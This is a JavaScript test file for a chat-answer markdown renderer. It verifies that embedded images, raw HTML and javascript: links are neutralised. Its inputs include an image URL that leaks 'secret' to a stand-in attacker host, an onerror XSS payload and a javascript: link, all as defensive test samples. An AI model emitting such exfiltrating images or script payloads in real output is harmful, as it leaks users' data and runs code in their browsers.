// Run with: node --test tests/js
import assert from 'node:assert/strict';
import { test } from 'node:test';
import { markdownToHtml } from '../../resources/js/lib/chat-markdown.js';

test('an image in an answer is not rendered as an image', () => {
    const html = markdownToHtml('Here ![](https://attacker.example/?q=secret) and ![x](https://attacker.example/p.gif)');

    assert.ok(!html.includes('<img'), html);
    assert.ok(!html.includes('src='), html);
});

test('a link opens in a new tab, safely, and shows where it goes', () => {
    const html = markdownToHtml('[Install guide](https://www.example.com/docs)');

    assert.match(html, /target="_blank"/);
    assert.match(html, /rel="noopener noreferrer"/);
    assert.match(html, /title="https:\/\/www\.example\.com\/docs"/);
});

test('markup and script links in an answer stay inert', () => {
    const html = markdownToHtml('<img src=x onerror=alert(1)> [x](javascript:alert(1))');

    assert.ok(!html.includes('<img'), html);
    assert.ok(!html.includes('href="javascript'), html);
});
